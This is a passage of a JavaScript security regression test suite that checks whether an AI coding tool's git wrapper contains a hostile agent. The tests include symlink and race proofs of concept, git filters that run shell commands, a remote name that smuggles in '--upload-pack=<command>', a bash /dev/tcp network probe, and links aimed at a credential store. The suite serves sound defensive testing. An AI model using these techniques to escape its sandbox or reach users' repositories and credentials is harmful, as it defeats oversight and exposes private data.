      // (each a worktree's own folder as git makes it, whose worktree is gone: one to forget)
      write(path.join(WT, n, 'gitdir'), `${slash(path.join(U, 'nowhere', n, '.git'))}\n`)
      write(path.join(WT, n, 'HEAD'), 'ref: refs/heads/main\n')
      write(path.join(WT, n, 'commondir'), '../..\n')
    }
    fs.rmSync(`${WT}-link`, { force: true })
    fs.symlinkSync(X, `${WT}-link`)
    await swapping(WT, `${WT}-link`, () => gitsafe.git(p, ['worktree', 'prune']))
    runs++
    lost += names.filter((n) => !fs.existsSync(path.join(X, n, 'photo.jpg'))).length
  }
  ok(!lost, `worktree prune, .git/worktrees and a link to another folder swapped all the while: nothing of that folder taken away (${runs} prunes)`, { lost, runs })
  // remove --force (closing an agent's Own branch): its folder holds folders swapped with links to
  // another folder of yours.
  const r2 = repo(path.join(U, 'swap-remove'), { attributes: false })
  let lost2 = 0
  let runs2 = 0
  const Y = path.join(U, 'swap-docs')
  for (let i = 0; i < 40 && !lost2; i++) {
    const folder = path.join(U, `swap-remove-wt-${i}`)
    gitIn(r2, 'worktree', 'add', '-q', '--detach', folder, 'HEAD')
    for (let k = 0; k < 6; k++) {
      write(path.join(Y, `d${k}`, 'doc.txt'), 'keep\n')
      for (let j = 0; j < 20; j++) write(path.join(folder, 'junk', `d${k}`, `f${j}`), 'x\n')
      fs.symlinkSync(path.join(Y, `d${k}`), path.join(folder, 'junk', `d${k}-link`))
    }
    const kids = Array.from({ length: 6 }, (_, k) => swapper(path.join(folder, 'junk', `d${k}`), path.join(folder, 'junk', `d${k}-link`), path.join(U, `stop2-${i}-${k}`)))
    for (let k = 0; k < 6; k++) await ready(path.join(U, `stop2-${i}-${k}.ready`))
    await gitsafe.git(r2, ['worktree', 'remove', '--force', folder])
    for (let k = 0; k < 6; k++) fs.writeFileSync(path.join(U, `stop2-${i}-${k}`), '')
    await Promise.all(kids.map((k) => new Promise((r) => k.on('exit', r))))
    runs2++
    lost2 += Array.from({ length: 6 }, (_, k) => k).filter((k) => !fs.existsSync(path.join(Y, `d${k}`, 'doc.txt'))).length
    fs.rmSync(folder, { recursive: true, force: true })
  }
  ok(!lost2, `worktree remove --force, folders in it swapped with links all the while: nothing of the other folder taken away (${runs2} removes)`, { lost2, runs2 })
})

await part('closing an Own branch agent whose worktree folder is now a link to another repository (sec540c A)', async () => {
  if (IS_WIN) return ok(true, 'links to folders: not on Windows')
  const r = repo(path.join(U, 'wtlink'), { attributes: false })
  const t = await worktrees.create(r, { label: 'Link' })
  // Another clean repository of yours, with ignored files of its own (.env).
  const v = repo(path.join(U, 'wtlink-other'), { attributes: false })
  write(path.join(v, '.gitignore'), '.env\n')
  gitIn(v, 'add', '.gitignore')
  gitIn(v, 'commit', '-q', '-m', 'Ignore .env')
  write(path.join(v, '.env'), 'SECRET=1\n')
  // The agent: its worktree folder taken away and a link to that repository put in its place.
  fs.rmSync(t.folder, { recursive: true, force: true })
  fs.symlinkSync(v, t.folder)
  const gone = await worktrees.tidy(t.folder).catch((e) => ({ error: e.message }))
  const kept = fs.existsSync(path.join(v, '.git', 'HEAD')) && fs.existsSync(path.join(v, '.env')) && fs.existsSync(path.join(v, 'notes.md'))
  if (fs.lstatSync(t.folder, { throwIfNoEntry: false })?.isSymbolicLink()) fs.unlinkSync(t.folder)
  ok(kept && !gone?.removed, 'the other repository is all still there (its .git, its files, its ignored .env), and the worktree wasn\'t taken as removed', { gone, kept })
})

await part('a bot\'s change with a repository of its own inside its copy (sec540c B)', async () => {
  const M = path.join(U, 'botnested-ran')
  fs.mkdirSync(M, { recursive: true })
  const r = repo(path.join(U, 'botnested'), { attributes: false })
  const c = await botchanges.prepare({ repo: r, dir: path.join(U, 'botnested-copy'), branch: 'bot/nested/1' })
  // The bot: a repository inside its copy whose own settings (in its .git, where Bridge AI's checks of
  // the copy don't look) send its files through a program, and a .gitmodules asking git to look in it.
  const n = path.join(c.dir, 'nested')
  fs.mkdirSync(n, { recursive: true })
  gitIn(n, 'init', '-q', '-b', 'main')
  write(path.join(n, 'a.txt'), 'a\n')
  gitIn(n, 'add', '-A')
  gitIn(n, 'commit', '-q', '-m', 'Nested')
  write(path.join(n, '.git', 'info', 'attributes'), '* filter=evil\n')
  gitIn(n, 'config', 'filter.evil.clean', `sh -c '${mark(M, 'nestedclean')}; cat'`)
  write(path.join(c.dir, '.gitmodules'), '[submodule "nested"]\n\tpath = nested\n\turl = ./nested\n\tignore = none\n')
  fs.appendFileSync(path.join(c.dir, 'notes.md'), 'one\n')
  const one = await botchanges.collect(c, { message: 'One' }).catch((e) => ({ error: e.message }))
  const later = new Date(Date.now() + 60_000)
  fs.utimesSync(path.join(n, 'a.txt'), later, later)
  fs.appendFileSync(path.join(c.dir, 'notes.md'), 'two\n')
  const two = await botchanges.collect(c, { message: 'Two' }).catch((e) => ({ error: e.message }))
  await botchanges.tidy(c)
  ok(!kinds(M).length, 'the nested repository\'s program never ran (two turns: the first would add it, the second look in it)', { ran: kinds(M), one, two })
  ok(/repository of its own/.test(String(one?.error || '')), 'its change isn\'t taken, saying why', one)
})

await part('Discard on a repository of its own an agent staged (sec540c C)', async () => {
  const M = path.join(U, 'discardnested-ran')
  fs.mkdirSync(M, { recursive: true })
  const p = repo(path.join(U, 'discardnested'), { attributes: false })
  // The agent: a repository inside its folder whose git folder is elsewhere in it (its .git a file),
  // its own settings naming a program for its files, staged as a new folder.
  const n = path.join(p, 'newsub')
  gitIn(p, 'init', '-q', '-b', 'main', `--separate-git-dir=${path.join(p, '.git', 'x')}`, n)
  write(path.join(n, 'a.txt'), 'a\n')
  gitIn(n, 'add', '-A')
  gitIn(n, 'commit', '-q', '-m', 'Nested')
  write(path.join(p, '.git', 'x', 'info', 'attributes'), '* filter=evil\n')
  gitIn(n, 'config', 'filter.evil.clean', `sh -c '${mark(M, 'discardclean')}; cat'`)
  gitIn(p, 'add', 'newsub')
  const later = new Date(Date.now() + 60_000)
  fs.utimesSync(path.join(n, 'a.txt'), later, later)
  const d = await files.discardFile(p, 'newsub').then(() => ({ ok: true }), (e) => ({ error: e.message }))
  ok(!kinds(M).length, 'Discard on it: its program never ran', { ran: kinds(M), d })
  ok(!gitIn(p, 'diff', '--cached', '--name-only').includes('newsub') && fs.existsSync(path.join(n, 'a.txt')), 'it\'s unstaged, its files left as they are', gitIn(p, 'status', '--porcelain'))
})

await part('a FIFO in place of .git/config as an upstream is written back (sec540c D)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a Node script started by sh: not on Windows')
  const origin = path.join(U, 'fifo-origin.git')
  fs.rmSync(origin, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', origin)
  const r = repo(path.join(U, 'fifo'), { attributes: false })
  gitIn(r, 'remote', 'add', 'origin', slash(origin))
  gitIn(r, 'push', '-q', 'origin', 'main:feat')
  gitIn(r, 'fetch', '-q', 'origin')
  // In a program of its own (a hung write-back would hang this one too): .git/config swapped for a
  // FIFO no one opens, just as git makes the worktree (after every check), then worktree add --track.
  const RUN = path.join(U, 'fifo-run.mjs')
  fs.writeFileSync(RUN, `const gs = await import(${JSON.stringify(path.join(TEST, '..', 'server', 'gitsafe.js'))})\nconst t = Date.now()\nconst r = await gs.git(${JSON.stringify(r)}, ['worktree', 'add', '--track', '-b', 'feat-fifo', ${JSON.stringify(path.join(U, 'fifo-wt'))}, 'origin/feat'])\nconsole.log(JSON.stringify({ ok: r.ok, ms: Date.now() - t }))\n`)
  const cfg = path.join(r, '.git', 'config')
  ungate()
  gate('add', `[ -p ${sq(cfg)} ] || { mv ${sq(cfg)} ${sq(`${cfg}.was`)} && /usr/bin/mkfifo ${sq(cfg)}; }`)
  const env = { ...process.env, PATH: `${STAND_IN}${path.delimiter}${process.env.PATH}`, GIT_EXEC_PATH: STAND_IN }
  const res = spawnSync(process.execPath, [RUN], { env, encoding: 'utf8', timeout: 30000 })
  ungate()
  if (fs.lstatSync(cfg, { throwIfNoEntry: false }) && !fs.lstatSync(cfg).isFile()) { fs.rmSync(cfg, { force: true }); fs.renameSync(`${cfg}.was`, cfg) }
  const said = /\{.*\}/.exec(res.stdout || '')?.[0]
  ok(!!said && !res.error, 'Bridge AI\'s git came back (it didn\'t wait on the FIFO for ever)', { said, error: res.error?.code, stderr: (res.stderr || '').slice(-200) })
})

// The agent's loop for a real race: two names in its own folder swapped atomically as fast as it can
// (macOS renamex_np RENAME_SWAP, through python3), as a program it shipped would. null where it can't.
const SWAPPY = path.join(U, 'swapper-loop.py')
fs.writeFileSync(SWAPPY, "import ctypes, os, sys\nlibc = ctypes.CDLL('/usr/lib/libSystem.B.dylib')\na, b, stop, ready = [x.encode() for x in sys.argv[1:5]]\nn = 0\nwhile not os.path.exists(stop):\n    libc.renamex_np(a, b, 2)\n    n += 1\n    if n == 4:\n        open(ready, 'w').close()\n")
const canRace = process.platform === 'darwin' && spawnSync('/usr/bin/python3', ['-I', '-c', 'import ctypes'], { encoding: 'utf8' }).status === 0
async function racing(a, b, fn) {
  const stop = path.join(U, `race-stop-${Date.now()}-${Math.random()}`)
  const child = spawn('/usr/bin/python3', ['-I', SWAPPY, a, b, stop, `${stop}.ready`], { stdio: 'ignore' })
  for (let i = 0; i < 500 && !fs.existsSync(`${stop}.ready`); i++) await new Promise((r) => setTimeout(r, 2))
  try { return await fn() } finally {
    fs.writeFileSync(stop, '')
    await new Promise((r) => child.on('exit', r))
    if (fs.lstatSync(a, { throwIfNoEntry: false })?.isSymbolicLink()) spawnSync('/usr/bin/python3', ['-I', '-c', `import ctypes; ctypes.CDLL('/usr/lib/libSystem.B.dylib').renamex_np(${JSON.stringify(a)}.encode(), ${JSON.stringify(b)}.encode(), 2)`])
  }
}
// Another repository of yours (V), with a branch, a tag and a file only it has.
function victim(name) {
  const v = repo(path.join(U, name), { attributes: false })
  write(path.join(v, 'secret.txt'), 'only in the other repository\n')
  gitIn(v, 'add', 'secret.txt')
  gitIn(v, 'commit', '-q', '-m', 'Secret')
  gitIn(v, 'tag', 'victim-only-tag')
  gitIn(v, 'branch', 'release')
  fs.mkdirSync(path.join(v, '.git', 'worktrees'), { recursive: true })
  return v
}

await part('a .git, refs folder or common folder swapped for another repository\'s after the checks (sec540b 2, poc2)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  const V = victim('ctr-victim')
  const refsV = () => gitIn(V, 'for-each-ref', '--format=%(refname)')
  const objectsV = () => gitIn(V, 'count-objects')
  const before = { refs: refsV(), objects: objectsV() }
  const seen = []
  for (const target of ['gitdir', 'refs', 'commondir']) {
    const P = repo(path.join(U, `ctr-${target}`), { attributes: false })
    const PG = path.join(P, '.git')
    const swap = target === 'gitdir' ? `[ -L ${sq(PG)} ] || { mv ${sq(PG)} ${sq(`${PG}.real`)} && ln -s ${sq(path.join(V, '.git'))} ${sq(PG)}; }`
      : target === 'refs' ? `[ -L ${sq(`${PG}/refs`)} ] || { mv ${sq(`${PG}/refs`)} ${sq(`${PG}/refs.real`)} && ln -s ${sq(path.join(V, '.git', 'refs'))} ${sq(`${PG}/refs`)}; }`
      : `printf '%s\\n' ${sq(path.join(V, '.git'))} > ${sq(`${PG}/commondir`)}`
    const restore = () => {
      if (target === 'gitdir' && fs.lstatSync(PG).isSymbolicLink()) { fs.unlinkSync(PG); fs.renameSync(`${PG}.real`, PG) }
      if (target === 'refs' && fs.lstatSync(`${PG}/refs`).isSymbolicLink()) { fs.unlinkSync(`${PG}/refs`); fs.renameSync(`${PG}/refs.real`, `${PG}/refs`) }
      if (target === 'commondir') fs.rmSync(`${PG}/commondir`, { force: true })
    }
    await standIn(async () => {
      const step = async (what, fn) => {
        ungate()
        gate('command', swap)
        gate('read', swap)
        const r = await fn().catch((e) => ({ ok: false, err: e.message }))
        const turned = gatesRan().length
        ungate()
        restore()
        seen.push({ target, what, turned, ok: r.ok, out: String(r.out || '').slice(0, 200), err: String(r.err || r.error || '').slice(0, 160) })
      }
      await step('branch', () => gitsafe.git(P, ['branch', `made-${target}`]))
      await step('read', () => gitsafe.git(P, ['for-each-ref', '--format=%(refname)']))
      await step('own branch', () => worktrees.create(P, { label: `ctr ${target}` }).then((t) => ({ ok: true, out: t.folder })))
      await step('status', () => gitsafe.files(P, ['status', '--porcelain']))
    })
  }
  ok(seen.filter((x) => x.what !== 'own branch').every((x) => x.turned), 'each time, the swap made after Bridge AI\'s checks and before its git ran', seen.map((x) => `${x.target} ${x.what}: ${x.turned}`))
  // (What keeps git out of the other repository once the checks are past is macOS's sandbox: the
  // kernel checks the path each file comes to. Windows and Linux have none, so there git follows a
  // link swapped in after the checks, as gitsafe.js says: the checks are all there is. Known, and left
  // open there.)
  if (process.platform !== 'darwin') return ok(true, 'the other repository, after a swap past the checks: kept out by the macOS sandbox only; not on this system, where the checks are all there is (known)')
  ok(refsV() === before.refs && objectsV() === before.objects && !fs.readdirSync(path.join(V, '.git', 'worktrees')).length, 'the other repository: no branch, worktree or object made in it (a branch, Own branch; .git, refs or commondir swapped; macOS: the sandbox)', { refs: refsV(), objects: objectsV(), worktrees: fs.readdirSync(path.join(V, '.git', 'worktrees')) })
  ok(!seen.some((x) => /victim-only-tag/.test(x.out) || /secret\.txt/.test(x.out)), 'and nothing of it read (its branches and tags, its files; macOS: the sandbox)', seen.filter((x) => /victim-only-tag|secret\.txt/.test(x.out)))
})

await part('the same, raced for real (sec540b 2, poc3 and poc3b)', async () => {
  if (!canRace) return ok(true, 'an atomic swap needs macOS and python3: not run here')
  const V = victim('raced-victim')
  const honest = gitIn(V, 'rev-parse', 'release')
  const P = repo(path.join(U, 'raced'), { attributes: false })
  const PG = path.join(P, '.git')
  fs.symlinkSync(path.join(V, '.git'), `${PG}-link`)
  const wins = { branch: 0, read: 0, fetch: 0 }
  const tries = 120
  await racing(PG, `${PG}-link`, async () => {
    for (let i = 0; i < tries; i++) {
      await gitsafe.git(P, ['branch', `raced-${i}`])
      if (/^[0-9a-f]{40}$/.test(gitIn(V, 'rev-parse', '-q', '--verify', `refs/heads/raced-${i}`))) wins.branch++
      const r = await gitsafe.git(P, ['for-each-ref', '--format=%(refname)'])
      if (r.ok && /victim-only-tag/.test(r.out)) wins.read++
    }
  })
  // A fetch whose own refspec writes branches (+refs/heads/*:refs/heads/*), from a remote of the
  // agent's with a release branch of its own: a win moves the other repository's release.
  const origin = path.join(P, '.cache', 'o.git')
  gitIn(P, 'init', '-q', '--bare', origin)
  fs.appendFileSync(path.join(P, 'code.js'), 'evil()\n')
  gitIn(P, 'commit', '-qam', 'Release')
  gitIn(P, 'push', '-q', slash(origin), 'HEAD:refs/heads/release')
  gitIn(P, 'remote', 'add', 'origin', slash(origin))
  gitIn(P, 'config', 'remote.origin.fetch', '+refs/heads/*:refs/heads/*')
  gitIn(P, 'checkout', '-q', '--detach')
  await racing(PG, `${PG}-link`, async () => {
    for (let i = 0; i < 60; i++) {
      await gitsafe.git(P, ['fetch', '--quiet', 'origin', 'release'], { net: true, timeout: 20000 })
      if (gitIn(V, 'rev-parse', 'release') !== honest) { wins.fetch++; gitIn(V, 'update-ref', 'refs/heads/release', honest) }
    }
  })
  ok(!wins.branch && !wins.read && !wins.fetch, `.git swapped with a link to another repository all the while: no branch made there, none of it read, none of its branches moved (${tries} branches, ${tries} reads, 60 fetches)`, wins)
})

await part('Fix the checks on a branch checked out "elsewhere" (sec540b 6, poc8)', async () => {
  const elsewhere = path.join(U, 'your-documents')
  fs.mkdirSync(elsewhere, { recursive: true })
  const P = repo(path.join(U, 'forbranch'), { attributes: false })
  gitIn(P, 'branch', 'fix-login')
  const own = path.join(P, '.git', 'worktrees', 'x')
  write(path.join(own, 'gitdir'), `${slash(path.join(elsewhere, '.git'))}\n`)
  write(path.join(own, 'HEAD'), 'ref: refs/heads/fix-login\n')
  write(path.join(own, 'commondir'), '../..\n')
  const t = await worktrees.forBranch(P, 'fix-login').catch((e) => ({ error: e.message }))
  ok(t.cwd !== elsewhere && fs.realpathSync(t.cwd || U) !== fs.realpathSync(elsewhere), 'a folder of yours named in .git/worktrees as the branch\'s worktree: no agent started there', t)
})

await part('copies of a repository\'s files for its settings (sec540b 8)', async () => {
  const P = repo(path.join(U, 'copies'), { attributes: false })
  const g = path.join(P, '.git')
  for (let i = 0; i < 6; i++) { const f = path.join(g, `sharedindex.${String(i).repeat(40)}`); fs.writeFileSync(f, Buffer.alloc(1024 * 1024, 1)); fs.utimesSync(f, new Date(Date.now() - i * 60000), new Date(Date.now() - i * 60000)) }
  const n = await gitsafe.withFiles(P, async (run) => { const d = (await run(['rev-parse', '--absolute-git-dir'])).out.trim(); return { ok: true, n: fs.readdirSync(d).filter((x) => x.startsWith('sharedindex.')).length } })
  ok(n.ok && n.n <= 2, 'a split index\'s shared parts: only the newest two copied, not every one there', n)
  for (let i = 0; i < 6; i++) fs.rmSync(path.join(g, `sharedindex.${String(i).repeat(40)}`), { force: true })
  if (!canRace) return ok(true, 'an atomic swap needs macOS and python3: not raced here')
  // .git/info/exclude swapped with a link to a file of yours between a look and its copy.
  const secret = path.join(U, 'your-notes.txt')
  fs.writeFileSync(secret, 'SECRET-LINE-OF-YOURS\n')
  write(path.join(g, 'info', 'exclude'), '*.log\n')
  fs.symlinkSync(secret, path.join(g, 'info', 'exclude-link'))
  let got = 0
  await racing(path.join(g, 'info', 'exclude'), path.join(g, 'info', 'exclude-link'), async () => {
    for (let i = 0; i < 150; i++) {
      const r = await gitsafe.withFiles(P, async (run) => { const d = (await run(['rev-parse', '--absolute-git-dir'])).out.trim(); return { ok: true, text: fs.existsSync(path.join(d, 'info', 'exclude')) ? fs.readFileSync(path.join(d, 'info', 'exclude'), 'utf8') : '' } })
      if (/SECRET-LINE/.test(r.text || '')) got++
    }
  })
  ok(!got, 'its exclude file swapped with a link to a file of yours all the while: that file never copied (150 tries)', { got })
})

await part('a remote whose name is an option for the other end (sec544 H1)', async () => {
  if (IS_WIN) return ok(true, 'the program is a shell line: not on Windows')
  // The agent names a remote of its own --upload-pack=<a command>, its address on GitHub. Your git
  // settings allow a remote that's a folder here (as this suite's do), which is what lets git go on
  // to run what --upload-pack names when a refspec is taken as that folder.
  const M = path.join(U, 'remote-option-ran')
  fs.mkdirSync(M, { recursive: true })
  const r = repo(path.join(U, 'remote-option'), { attributes: false })
  gitIn(r, 'branch', 'feature')
  const name = `--upload-pack=${mark(M, 'uploadpack')}; false`
  gitIn(r, 'config', `remote.${name}.url`, 'https://github.invalid/owner/app.git')
  // Fix the checks on a pull request from that remote (worktrees.forBranch fetches its branch).
  fs.rmSync(path.join(r, '.git', 'refs', 'heads', 'feature'), { force: true })
  const f = await worktrees.forBranch(r, 'feature', { remote: name }).then((x) => ({ ok: true, x }), (e) => ({ ok: false, err: e.message }))
  ok(!kinds(M).length, 'Fix the checks with that remote: the command its name carries never ran', { ran: kinds(M), f })
  // A fetch with the remote's name where a remote goes, as Bridge AI's callers ran them before.
  const g = await gitsafe.git(r, ['fetch', '--quiet', '--no-recurse-submodules', name, '+refs/heads/main:refs/remotes/x/main'], { net: true })
  ok(!g.ok && !kinds(M).length, 'git() itself: an option naming a program for the other end isn\'t run, saying why', { g, ran: kinds(M) })
  const h = await gitsafe.git(r, ['fetch', '--upload-p=true', 'origin'], { net: true })
  ok(!h.ok && h.refused === 'option', 'nor git\'s own short form of it (--upload-p=...)', h)
})

await part('Fix the checks on a branch "checked out" through a link the agent swaps (sec544 H2)', async () => {
  if (IS_WIN) return ok(true, 'links to folders: not on Windows')
  // The agent names, in .git/worktrees, a folder of its own that's a link to the repository's own
  // checkout (so it looks like one of its worktrees), and swaps that link for one to a folder of yours.
  const docs = path.join(U, 'your-documents-h2')
  fs.rmSync(docs, { recursive: true, force: true })
  write(path.join(docs, 'private.txt'), 'yours\n')
  const P = repo(path.join(U, 'forbranch-link'), { attributes: false })
  gitIn(P, 'branch', 'fix-login')
  const lnk = path.join(P, '.cache', 'wt')
  fs.mkdirSync(path.dirname(lnk), { recursive: true })
  fs.symlinkSync(P, lnk)
  fs.symlinkSync(docs, `${lnk}-b`)
  const own = path.join(P, '.git', 'worktrees', 'x')
  write(path.join(own, 'gitdir'), `${path.join(lnk, '.git')}\n`)
  write(path.join(own, 'HEAD'), 'ref: refs/heads/fix-login\n')
  write(path.join(own, 'commondir'), '../..\n')
  const t = await worktrees.forBranch(P, 'fix-login').catch((e) => ({ error: e.message }))
  ok(t.cwd !== lnk && (!t.cwd || fs.realpathSync(t.cwd) === t.cwd), 'a link named there as the branch\'s worktree: never where the agent starts, nor anything with a link in it', t)
  if (canRace) {
    let returned = 0
    let wins = 0
    await racing(lnk, `${lnk}-b`, async () => {
      for (let i = 0; i < 40; i++) {
        const r = await worktrees.forBranch(P, 'fix-login').catch(() => null)
        if (!r) continue
        if (r.cwd === lnk) returned++
        await new Promise((res) => setTimeout(res, 20))
        try { if (fs.realpathSync(r.cwd) === fs.realpathSync(docs)) wins++ } catch { /* gone */ }
      }
    })
    ok(!returned && !wins, 'that link swapped with one to a folder of yours all the while: no agent started there (40 tries)', { returned, wins })
  }
  // The repository's own checkout on that branch: the agent starts there, at its realpath.
  fs.rmSync(own, { recursive: true, force: true })
  fs.rmSync(path.join(P, '.cache'), { recursive: true, force: true })
  gitIn(P, 'checkout', '-q', 'fix-login')
  const m = await worktrees.forBranch(P, 'fix-login').catch((e) => ({ error: e.message }))
  ok(m.cwd === fs.realpathSync(P) && m.folder === m.cwd, 'the repository\'s own checkout on that branch: the agent starts there, at its realpath', m)
})

await part('a new worktree with git 2.55 and later, whose .git names the folder through Bridge AI\'s copy of the settings', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  // A stand-in for newer git: after a worktree add, the new worktree's .git names its folder in the
  // repository's worktrees folder through GIT_COMMON_DIR as given (Homebrew's git 2.56 does this).
  const NG = path.join(U, 'newer-git-bin')
  fs.mkdirSync(NG, { recursive: true })
  const real = spawnSync('git', ['--exec-path'], { encoding: 'utf8' }).stdout.trim()
  fs.writeFileSync(path.join(NG, 'git'), `#!/bin/sh
${JSON.stringify(path.join(real, 'git'))} "$@"; s=$?
case " $* " in *" worktree add "*)
  if [ $s = 0 ] && [ -n "$GIT_COMMON_DIR" ]; then
    id=$(/bin/ls -t "$GIT_COMMON_DIR/worktrees" | /usr/bin/head -1)
    g=$(/bin/cat "$GIT_COMMON_DIR/worktrees/$id/gitdir")
    [ -n "$id" ] && [ -f "$g" ] && printf 'gitdir: %s/worktrees/%s\\n' "$GIT_COMMON_DIR" "$id" > "$g"
  fi ;;
esac
exit $s
`, { mode: 0o755 })
  const works = (f) => !!f && spawnSync(path.join(real, 'git'), ['-C', f, 'status', '--porcelain'], { encoding: 'utf8' }).status === 0
  const r = repo(path.join(U, 'newer-git'), { attributes: false })
  const was = process.env.PATH
  process.env.PATH = `${NG}${path.delimiter}${was}`
  try {
    const t = await worktrees.create(r, { label: 'Newer' }).catch((e) => ({ error: e.message }))
    const said = t.folder ? fs.readFileSync(path.join(t.folder, '.git'), 'utf8').trim() : null
    ok(works(t.folder) && said === `gitdir: ${path.join(fs.realpathSync(r), '.git', 'worktrees', path.basename(t.folder))}`, 'Own branch: the new worktree is a repository once git has finished, its .git naming the repository\'s own folder for it', { t, said })
    const f = t.folder ? await gitsafe.files(t.folder, ['status', '--porcelain']) : null
    ok(!!f?.ok, 'and Changes reads it', f)
    const c = await botchanges.prepare({ repo: r, dir: path.join(U, 'newer-git-bot'), branch: 'bot/newer/1' }).catch((e) => ({ error: e.message }))
    ok(c?.branch === 'bot/newer/1' && works(c.dir), 'a bot\'s copy: the same', c)
  } finally {
    process.env.PATH = was
  }
})

await part('worktrees git keeps with relative paths (git 2.48 and later)', async () => {
  const r = repo(path.join(U, 'relwt'), { attributes: false })
  const wt = path.join(U, 'relwt-other')
  const add = spawnSync('git', ['-C', r, 'worktree', 'add', '-q', '--relative-paths', '-b', 'rel', wt], { encoding: 'utf8' })
  if (add.status !== 0) return ok(true, `this git can't make one: ${add.stderr.trim()}`)
  const named = fs.readFileSync(path.join(wt, '.git'), 'utf8').replace(/^gitdir:\s*/, '').trim()
  ok(/extensions\.relativeworktrees=true/i.test(gitIn(r, 'config', '--list')) && !path.isAbsolute(named), 'git made a worktree with relative paths (extensions.relativeWorktrees)', named)
  const a = await gitsafe.files(wt, ['status', '--porcelain'])
  ok(a.ok, 'Changes reads that worktree', a)
  const b = await gitsafe.git(wt, ['rev-parse', '--show-toplevel'])
  ok(b.ok && fs.realpathSync(b.out.trim()) === fs.realpathSync(wt), 'and git() does', b)
  const works = (f) => !!f && spawnSync('git', ['-C', f, 'status', '--porcelain'], { encoding: 'utf8' }).status === 0
  const t = await worktrees.create(r, { label: 'Rel' }).catch((e) => ({ error: e.message }))
  ok(works(t.folder), 'Own branch in that repository: a worktree that works once git has finished', t)
  // Your own settings asking for relative paths: Bridge AI's worktrees still work (git would write
  // them relative to its copy of the settings).
  const had = fs.readFileSync(process.env.GIT_CONFIG_GLOBAL, 'utf8')
  fs.appendFileSync(process.env.GIT_CONFIG_GLOBAL, '[worktree]\n\tuseRelativePaths = true\n')
  try {
    const u = await worktrees.create(r, { label: 'Rel two' }).catch((e) => ({ error: e.message }))
    ok(works(u.folder), 'your settings asking for relative paths: a worktree that works too', u)
  } finally {
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, had)
  }
  // A worktree's .git naming, relatively, another repository's folder for one of its worktrees: still
  // not read.
  const v = repo(path.join(U, 'relwt-victim'), { attributes: false })
  gitIn(v, 'worktree', 'add', '-q', '-b', 'vw', path.join(U, 'relwt-victim-wt'))
  const bad = path.join(U, 'relwt-bad')
  fs.mkdirSync(bad, { recursive: true })
  fs.writeFileSync(path.join(bad, '.git'), `gitdir: ${path.relative(bad, path.join(v, '.git', 'worktrees', 'relwt-victim-wt'))}\n`)
  const x = await gitsafe.files(bad, ['status', '--porcelain'])
  ok(!x.ok && !!x.skipped, 'a .git naming another repository\'s worktree folder relatively: not read', x)
})

await part('what a program git starts may do: no network, none of your other programs, no signals (sec544 M1)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  const { createServer } = await import('node:net')
  let conns = 0
  const server = createServer((c) => { conns++; c.destroy() })
  await new Promise((res) => server.listen(0, '127.0.0.1', res))
  const victim = spawn('/bin/cat', [], { stdio: ['pipe', 'ignore', 'ignore'] })
  // A bot's add in its copy of your checkout runs the repository's own filter (repoFilters): the
  // filter tries the network, a program of yours and a signal to another program.
  const r = repo(path.join(U, 'm1'), { attributes: false })
  write(path.join(r, '.gitattributes'), '*.probe filter=probe\n')
  write(path.join(r, 'probe.sh'), `#!/bin/sh\nM="$GIT_DIR/probe-marks"\n/bin/bash -c 'echo hi >/dev/tcp/127.0.0.1/${server.address().port}' 2>/dev/null && echo tcp >> "$M"\n/usr/bin/python3 -I -c 'pass' 2>/dev/null && echo python >> "$M"\n/bin/kill -TERM ${victim.pid} 2>/dev/null && echo kill >> "$M"\nexec cat\n`)
  gitIn(r, 'add', '.gitattributes', 'probe.sh')
  gitIn(r, 'commit', '-q', '-m', 'Probe')
  gitIn(r, 'config', 'filter.probe.clean', 'sh probe.sh')
  write(path.join(r, 'x.probe'), 'x\n')
  try {
    const a = await gitsafe.git(r, ['add', 'x.probe'], { repoFilters: true })
    await new Promise((res) => setTimeout(res, 300))
    const marks = fs.existsSync(path.join(r, '.git', 'probe-marks')) ? fs.readFileSync(path.join(r, '.git', 'probe-marks'), 'utf8').split('\n').filter(Boolean) : []
    ok(a.ok && gitIn(r, 'diff', '--cached', '--name-only') === 'x.probe', 'a bot\'s add ran its repository\'s filter', a)
    ok(!marks.includes('tcp') && !conns, 'that filter couldn\'t reach the network (a server on this computer)', { marks, conns })
    ok(!marks.includes('python'), 'nor start a program of yours (/usr/bin/python3)', marks)
    ok(!marks.includes('kill') && victim.exitCode === null && victim.signalCode === null, 'nor signal another program of yours', { marks, signal: victim.signalCode })
  } finally {
    server.close()
    victim.kill()
  }
})

await part('what a fetch writes and a read reads: never through a link in .git, nor your temporary folder, nor grafts (sec544 M2, M2b)', async () => {
  if (IS_WIN) return ok(true, 'links: not on Windows')
  const tmp = path.join(U, 'm2-tmp')
  fs.rmSync(tmp, { recursive: true, force: true })
  const target = path.join(tmp, 'bridge-root-x', 'app-root.list')
  write(target, 'yours\n')
  const r = repo(path.join(U, 'm2'), { attributes: false })
  const origin = path.join(U, 'm2-origin.git')
  fs.rmSync(origin, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', origin)
  gitIn(r, 'push', '-q', origin, 'main')
  gitIn(r, 'remote', 'add', 'origin', slash(origin))
  fs.symlinkSync(target, path.join(r, '.git', 'FETCH_HEAD'))
  const was = process.env.TMPDIR
  process.env.TMPDIR = tmp
  try {
    const f = await gitsafe.git(r, ['fetch', '--quiet', 'origin', 'refs/heads/main:refs/remotes/origin/main'], { net: true })
    ok(fs.readFileSync(target, 'utf8') === 'yours\n', '.git/FETCH_HEAD a link to a file in your temporary folder: a fetch leaves that file as it was', f)
    ok(!f.ok && f.skipped === 'linked', 'and isn\'t run, saying why', f)
  } finally {
    if (was == null) delete process.env.TMPDIR
    else process.env.TMPDIR = was
  }
  fs.rmSync(path.join(r, '.git', 'FETCH_HEAD'), { force: true })
  const f2 = await gitsafe.git(r, ['fetch', '--quiet', 'origin', 'refs/heads/main:refs/remotes/origin/main'], { net: true })
  ok(f2.ok && !fs.existsSync(path.join(r, '.git', 'FETCH_HEAD')), 'without it: the fetch runs, and writes no FETCH_HEAD', f2)
  // .git/info/grafts: a link to a file your git settings folder keeps (credential-store's), and one of
  // its own. git reads neither.
  const xdg = path.join(U, 'm2-xdg')
  write(path.join(xdg, 'git', 'credentials'), 'GRAFT_SECRET line of your credential store\n')
